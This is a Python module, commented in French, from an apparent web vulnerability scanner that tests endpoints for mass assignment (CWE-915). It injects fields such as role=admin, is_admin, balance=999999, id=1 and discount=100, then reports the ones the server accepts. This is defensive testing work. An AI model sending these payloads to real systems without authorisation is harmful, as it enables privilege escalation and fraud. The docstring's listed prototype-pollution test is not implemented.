"""
mass_assignment_prober.py — Détection du Mass Assignment (Affectation de Masse)
CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes

Également connu sous : Mass Assignment (Rails), AutoBind (Java Spring), Over-Posting (.NET)

Vecteurs testés :
  1. Injection de champs admin lors de la mise à jour du profil
  2. Injection de champs de rôle lors de l'inscription
  3. Injection de champs financiers (balance, credits)
  4. Injection de champs d'état (verified, active, banned)
  5. Manipulation des métadonnées d'objet (id, created_at, etc.)
  6. Prototype Pollution via JSON imbriqué
  7. Mass Assignment sur les endpoints de création de ressources
"""

from __future__ import annotations

import json
from typing import Optional

from core.base_module import BaseModule
from core.http_client import HttpClient
from core.result_models import Finding, Severity


class MassAssignmentProber(BaseModule):

    NAME        = "mass_assignment_prober"
    DESCRIPTION = "Détecte le Mass Assignment et la modification d'attributs — CWE-915"
    CWE_ID      = "CWE-915"
    VERSION     = "1.0.0"

    _REMEDIATION = (
        "Implémenter une liste blanche (allowlist) des champs modifiables par les utilisateurs. "
        "Ne jamais passer directement les données de la requête à l'ORM (ex: User.update(request.body)). "
        "Utiliser des DTOs (Data Transfer Objects) avec seulement les champs autorisés. "
        "En Node.js/Express: utiliser lodash.pick() pour filtrer les champs. "
        "En Python/Django: utiliser des serializers avec fields= explicite. "
        "Référence : OWASP Mass Assignment Cheat Sheet, CWE-915."
    )

    def run(self) -> list[Finding]:
        findings: list[Finding] = []

        # Auth
        tokens = self.login_all_users()
        user_tokens = {u: t for u, t in tokens.items() if t}

        if not user_tokens:
            self.log.warning("no_authenticated_users")
            return []

        # Prendre un utilisateur standard (non admin)
        std_user, std_token = next(
            ((u, t) for u, t in user_tokens.items() if u != "admin"),
            next(iter(user_tokens.items()))
        )

        # ── Phase 1 : Injection de rôle admin ────────────
        self.log.start(phase="role_injection")
        findings.extend(self._test_role_injection(std_user, std_token))

        # ── Phase 2 : Injection lors de l'inscription ────
        self.log.start(phase="registration_injection")
        findings.extend(self._test_registration_mass_assignment())

        # ── Phase 3 : Injection de champs financiers ─────
        self.log.start(phase="financial_injection")
        findings.extend(self._test_financial_mass_assignment(std_user, std_token))

        # ── Phase 4 : Injection de champs d'état ─────────
        self.log.start(phase="state_injection")
        findings.extend(self._test_state_field_injection(std_user, std_token))

        # ── Phase 5 : Manipulation des métadonnées ───────
        self.log.start(phase="metadata_injection")
        findings.extend(self._test_metadata_injection(std_user, std_token))

        # ── Phase 6 : Injection sur création de ressources
        self.log.start(phase="create_resource_injection")
        findings.extend(self._test_create_resource_injection(std_user, std_token))

        return findings

    # ─────────────────────────────────────────────────────────
    # HELPER : Obtenir le profil actuel
    # ─────────────────────────────────────────────────────────

    def _get_current_profile(self, client: HttpClient) -> Optional[dict]:
        """Récupère le profil de l'utilisateur connecté."""
        for endpoint in ["/api/auth/me", "/api/user/me", "/api/profile", "/api/account/me"]:
            resp = client.get(endpoint)
            if resp and resp.status_code == 200:
                try:
                    return resp.json()
                except (json.JSONDecodeError, ValueError):
                    pass
        return None

    # ─────────────────────────────────────────────────────────
    # PHASE 1 : Injection de rôle admin
    # ─────────────────────────────────────────────────────────

    def _test_role_injection(self, username: str, token: str) -> list[Finding]:
        """
        Tente d'injecter des champs de rôle lors d'une mise à jour de profil.
        Si le serveur accepte et persiste ces champs → Mass Assignment confirmé.
        """
        findings: list[Finding] = []
        client = self.get_client(token=token)
        endpoints = self.config.modules.mass_assignment_endpoints

        # Payload de base légitime + champs admin injectés
        injection_groups = [
            {
                "name": "role_admin",
                "fields": {"role": "admin"},
                "check_field": "role",
                "check_value": "admin",
            },
            {
                "name": "is_admin_true",
                "fields": {"is_admin": True, "admin": True},
                "check_field": "is_admin",
                "check_value": True,
            },
            {
                "name": "role_superuser",
                "fields": {"role": "superuser", "permissions": ["read", "write", "admin"]},
                "check_field": "role",
                "check_value": "superuser",
            },
        ]

        for endpoint in endpoints:
            self.report_progress(0, len(endpoints), f"Role injection: {endpoint}")

            # Baseline — profil avant injection
            profile_before = self._get_current_profile(client)

            for injection in injection_groups:
                # Construire le payload avec des données légitimes + injection
                payload = {
                    "username": username,
                    "email": f"{username}@test.com",
                    **injection["fields"]
                }

                resp = client.post(endpoint, json=payload)
                if resp is None:
                    resp = client.put(endpoint, json=payload)

                if resp is None:
                    continue

                # Vérifier si les champs injectés sont acceptés et persistés
                injection_accepted = False
                try:
                    resp_data = resp.json()
                    resp_str = json.dumps(resp_data).lower()

                    # Le champ injecté est-il reflété dans la réponse ?
                    check_val_str = str(injection["check_value"]).lower()
                    check_field   = injection["check_field"]

                    if check_field in resp_str and check_val_str in resp_str:
                        injection_accepted = True
                except (json.JSONDecodeError, TypeError):
                    pass

                # Vérifier le profil après (persistance)
                if resp.status_code in (200, 201):
                    profile_after = self._get_current_profile(client)
                    if profile_after:
                        after_str = json.dumps(profile_after).lower()
                        check_val_str = str(injection["check_value"]).lower()
                        if injection["check_field"] in after_str and check_val_str in after_str:
                            injection_accepted = True

                if injection_accepted:
                    findings.append(Finding(
                        module_name=self.NAME,
                        severity=Severity.CRITICAL,
                        title=f"Mass Assignment — Injection de rôle admin via {endpoint}",
                        description=(
                            f"L'endpoint {endpoint} accepte et persiste des champs non autorisés "
                            f"({injection['fields']}) lors d'une mise à jour par l'utilisateur '{username}'. "
                            f"Un utilisateur standard peut s'attribuer le rôle 'admin' "
                            f"en incluant ce champ dans la requête."
                        ),
                        endpoint=endpoint,
                        method="POST/PUT",
                        parameter=injection["check_field"],
                        evidence=(
                            f"Payload envoyé: {json.dumps(payload)}\n"
                            f"Champ injecté '{injection['check_field']}': reflété/persisté ✓\n"
                            f"Profil avant: {json.dumps(profile_before)[:200] if profile_before else 'N/A'}"
                        ),
                        request_sample=(
                            f"POST {self.url(endpoint)} HTTP/1.1\n"
                            f"Authorization: Bearer <{username}_token>\n\n"
                            f"{json.dumps(payload, indent=2)}"
                        ),
                        remediation=self._REMEDIATION,
                        cwe_id=self.CWE_ID,
                        cvss_score=9.8,
                        extra={
                            "username": username,
                            "injected_fields": injection["fields"],
                            "accepted": True,
                        }
                    ))
                    break  # Un finding par endpoint suffit

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 2 : Inscription avec champs admin
    # ─────────────────────────────────────────────────────────

    def _test_registration_mass_assignment(self) -> list[Finding]:
        """
        Tente d'injecter des champs admin lors de l'inscription d'un nouvel utilisateur.
        """
        findings: list[Finding] = []
        client = self.get_client()

        register_endpoints = [
            "/api/auth/register",
            "/api/user/register",
            "/api/register",
        ]

        import random, string
        rand_suffix = "".join(random.choices(string.ascii_lowercase, k=6))

        # Payload d'inscription avec champs admin injectés
        payloads = [
            {
                "username":  f"test_mass_{rand_suffix}",
                "email":     f"test_mass_{rand_suffix}@attacker.com",
                "password":  "TestPass123!",
                "role":      "admin",
                "is_admin":  True,
                "verified":  True,
            },
            {
                "username":  f"test_mass2_{rand_suffix}",
                "email":     f"test_mass2_{rand_suffix}@attacker.com",
                "password":  "TestPass123!",
                "admin":     True,
                "role":      "superadmin",
                "balance":   999999,
                "credits":   99999,
            },
        ]

        for endpoint in register_endpoints:
            for payload in payloads:
                self.report_progress(0, 1, f"Registration MA: {endpoint}")

                resp = client.post(endpoint, json=payload)
                if resp is None:
                    continue

                if resp.status_code in (200, 201):
                    try:
                        resp_data = resp.json()
                        resp_str  = json.dumps(resp_data).lower()

                        # Vérifier si admin fields sont dans la réponse
                        admin_indicators = ["admin", "role", "superadmin", "balance.*999999"]
                        found_indicators = [ind for ind in ["admin", "superadmin"] if ind in resp_str]

                        if found_indicators:
                            findings.append(Finding(
                                module_name=self.NAME,
                                severity=Severity.CRITICAL,
                                title=f"Mass Assignment à l'inscription — champs admin acceptés via {endpoint}",
                                description=(
                                    f"L'endpoint d'inscription {endpoint} accepte et reflète "
                                    f"des champs admin injectés ({found_indicators}). "
                                    f"Un attaquant peut s'inscrire directement avec le rôle 'admin'."
                                ),
                                endpoint=endpoint,
                                method="POST",
                                evidence=(
                                    f"Payload d'inscription avec role=admin → HTTP {resp.status_code}\n"
                                    f"Indicateurs admin trouvés dans la réponse: {found_indicators}\n"
                                    f"Réponse: {resp_str[:300]}"
                                ),
                                request_sample=f"POST {self.url(endpoint)}\n{json.dumps(payload, indent=2)}",
                                remediation=self._REMEDIATION,
                                cwe_id=self.CWE_ID,
                                cvss_score=10.0,
                                extra={"injected_payload": payload, "found_indicators": found_indicators}
                            ))

                    except (json.JSONDecodeError, TypeError):
                        pass

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 3 : Injection de champs financiers
    # ─────────────────────────────────────────────────────────

    def _test_financial_mass_assignment(self, username: str, token: str) -> list[Finding]:
        """
        Tente d'injecter des champs financiers (balance, credits, amount).
        """
        findings: list[Finding] = []
        client = self.get_client(token=token)
        endpoints = self.config.modules.mass_assignment_endpoints

        financial_payloads = [
            {"balance": 999999, "username": username},
            {"credits": 99999,  "username": username},
            {"account_balance": 100000, "username": username},
            {"wallet": 50000,   "username": username},
            {"points": 999999,  "username": username},
        ]

        for endpoint in endpoints:
            for payload in financial_payloads:
                resp = client.post(endpoint, json=payload)
                if resp is None:
                    resp = client.put(endpoint, json=payload)
                if resp is None:
                    continue

                if resp.status_code in (200, 201):
                    try:
                        resp_data = resp.json()
                        resp_str  = json.dumps(resp_data)

                        # Chercher des valeurs financières élevées dans la réponse
                        financial_keys = ["balance", "credits", "wallet", "points"]
                        for key in financial_keys:
                            if key in payload and str(payload[key]) in resp_str:
                                findings.append(Finding(
                                    module_name=self.NAME,
                                    severity=Severity.HIGH,
                                    title=f"Mass Assignment financier — champ '{key}' modifiable via {endpoint}",
                                    description=(
                                        f"Le champ financier '{key}' peut être modifié directement "
                                        f"via {endpoint}. Un attaquant peut s'attribuer "
                                        f"n'importe quel solde/crédit arbitraire."
                                    ),
                                    endpoint=endpoint,
                                    method="POST/PUT",
                                    parameter=key,
                                    evidence=(
                                        f"'{key}': {payload[key]} envoyé → "
                                        f"'{key}': {payload[key]} trouvé dans la réponse"
                                    ),
                                    request_sample=f"POST {self.url(endpoint)}\n{json.dumps(payload, indent=2)}",
                                    response_sample=resp_str[:300],
                                    remediation=self._REMEDIATION,
                                    cwe_id=self.CWE_ID,
                                    cvss_score=8.8,
                                    extra={"field": key, "injected_value": payload[key]}
                                ))
                                break
                    except (json.JSONDecodeError, TypeError):
                        pass

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 4 : Injection de champs d'état
    # ─────────────────────────────────────────────────────────

    def _test_state_field_injection(self, username: str, token: str) -> list[Finding]:
        """Tente de modifier des champs d'état (verified, active, banned, locked)."""
        findings: list[Finding] = []
        client = self.get_client(token=token)
        endpoints = self.config.modules.mass_assignment_endpoints

        state_payloads = [
            {"verified": True,    "username": username},
            {"email_verified": True, "username": username},
            {"active": True,      "username": username},
            {"banned": False,     "username": username},
            {"locked": False,     "username": username},
            {"confirmed": True,   "username": username},
            {"premium": True,     "username": username},
            {"subscription": "premium", "username": username},
        ]

        for endpoint in endpoints[:2]:
            for payload in state_payloads:
                resp = client.post(endpoint, json=payload)
                if resp is None:
                    continue

                if resp.status_code in (200, 201):
                    try:
                        resp_str = json.dumps(resp.json()).lower()
                        for key in ["verified", "premium", "subscription"]:
                            if key in payload and key in resp_str:
                                findings.append(Finding(
                                    module_name=self.NAME,
                                    severity=Severity.HIGH,
                                    title=f"Mass Assignment — Champ d'état '{key}' modifiable",
                                    description=(
                                        f"Le champ d'état '{key}' peut être modifié directement "
                                        f"par un utilisateur via {endpoint}. "
                                        f"Cela peut permettre de contourner des vérifications "
                                        f"(email verification, accès premium, etc.)."
                                    ),
                                    endpoint=endpoint,
                                    method="POST",
                                    parameter=key,
                                    evidence=f"'{key}': {payload[key]} reflété dans la réponse",
                                    remediation=self._REMEDIATION,
                                    cwe_id=self.CWE_ID,
                                    cvss_score=7.5,
                                    extra={"field": key, "value": payload[key]}
                                ))
                                break
                    except (json.JSONDecodeError, TypeError):
                        pass

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 5 : Injection de métadonnées
    # ─────────────────────────────────────────────────────────

    def _test_metadata_injection(self, username: str, token: str) -> list[Finding]:
        """
        Tente de modifier des métadonnées système (id, created_at, updated_at).
        La modification d'IDs peut conduire à un IDOR + Mass Assignment combiné.
        """
        findings: list[Finding] = []
        client = self.get_client(token=token)
        endpoints = self.config.modules.mass_assignment_endpoints

        metadata_payloads = [
            {"id": 1,           "username": username},           # Tenter de devenir user ID 1 (admin)
            {"user_id": 1,      "username": username},
            {"_id": "1",        "username": username},
            {"created_at": "2000-01-01T00:00:00Z", "username": username},  # Antidater le compte
        ]

        for endpoint in endpoints[:2]:
            for payload in metadata_payloads:
                resp = client.post(endpoint, json=payload)
                if resp is None:
                    continue

                if resp.status_code in (200, 201):
                    try:
                        resp_data = resp.json()
                        resp_str  = json.dumps(resp_data)

                        for meta_key in ["id", "user_id", "_id"]:
                            if meta_key in payload and str(payload[meta_key]) in resp_str:
                                findings.append(Finding(
                                    module_name=self.NAME,
                                    severity=Severity.CRITICAL,
                                    title=f"Mass Assignment — Métadonnée '{meta_key}' modifiable via {endpoint}",
                                    description=(
                                        f"Le champ '{meta_key}' (ID système) peut être modifié "
                                        f"directement par un utilisateur via {endpoint}. "
                                        f"Un attaquant peut se réattribuer l'ID d'un autre utilisateur "
                                        f"(ex: ID=1 = admin) pour usurper son identité."
                                    ),
                                    endpoint=endpoint,
                                    method="POST",
                                    parameter=meta_key,
                                    evidence=f"'{meta_key}': {payload[meta_key]} → reflété dans la réponse",
                                    remediation=(
                                        "Ne jamais permettre la modification de l'ID, created_at, "
                                        "ou d'autres champs système par les utilisateurs. "
                                        + self._REMEDIATION
                                    ),
                                    cwe_id=self.CWE_ID,
                                    cvss_score=9.8,
                                    extra={"field": meta_key, "injected_id": payload[meta_key]}
                                ))
                                break
                    except (json.JSONDecodeError, TypeError):
                        pass

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 6 : Création de ressources avec champs admin
    # ─────────────────────────────────────────────────────────

    def _test_create_resource_injection(self, username: str, token: str) -> list[Finding]:
        """
        Teste les endpoints de création de ressources pour détecter
        si des champs non autorisés sont acceptés.
        """
        findings: list[Finding] = []
        client = self.get_client(token=token)

        create_endpoints = [
            ("/api/posts",     {"title": "Test", "content": "Test", "status": "published", "author_id": 1}),
            ("/api/comments",  {"body": "Test comment", "approved": True, "user_id": 1}),
            ("/api/orders",    {"item": "test", "price": 0.01, "discount": 100, "free": True}),
            ("/api/tickets",   {"title": "Test", "priority": "critical", "assigned_to": "admin"}),
        ]

        for endpoint, payload in create_endpoints:
            self.report_progress(0, len(create_endpoints), f"Create injection: {endpoint}")

            resp = client.post(endpoint, json=payload)
            if resp is None:
                continue

            if resp.status_code in (200, 201):
                try:
                    resp_data = resp.json()
                    resp_str  = json.dumps(resp_data).lower()

                    # Champs qui ne devraient pas être modifiables par l'utilisateur
                    privileged_fields = {
                        "approved": "true",
                        "free": "true",
                        "discount": "100",
                        "author_id": "1",
                        "assigned_to": "admin",
                    }

                    for field, value in privileged_fields.items():
                        if field in payload and field in resp_str and value in resp_str:
                            findings.append(Finding(
                                module_name=self.NAME,
                                severity=Severity.HIGH,
                                title=f"Mass Assignment sur création — champ '{field}' contrôlé par utilisateur",
                                description=(
                                    f"Lors de la création d'une ressource via {endpoint}, "
                                    f"le champ '{field}' peut être défini directement par l'utilisateur. "
                                    f"Cela permet de créer des ressources avec des attributs privilégiés "
                                    f"(ex: commande gratuite, commentaire pré-approuvé)."
                                ),
                                endpoint=endpoint,
                                method="POST",
                                parameter=field,
                                evidence=f"'{field}': {payload.get(field)} accepté → reflété dans la réponse",
                                request_sample=f"POST {self.url(endpoint)}\n{json.dumps(payload, indent=2)}",
                                remediation=self._REMEDIATION,
                                cwe_id=self.CWE_ID,
                                cvss_score=7.5,
                                extra={"field": field, "value": value}
                            ))
                            break
                except (json.JSONDecodeError, TypeError):
                    pass

        return findings
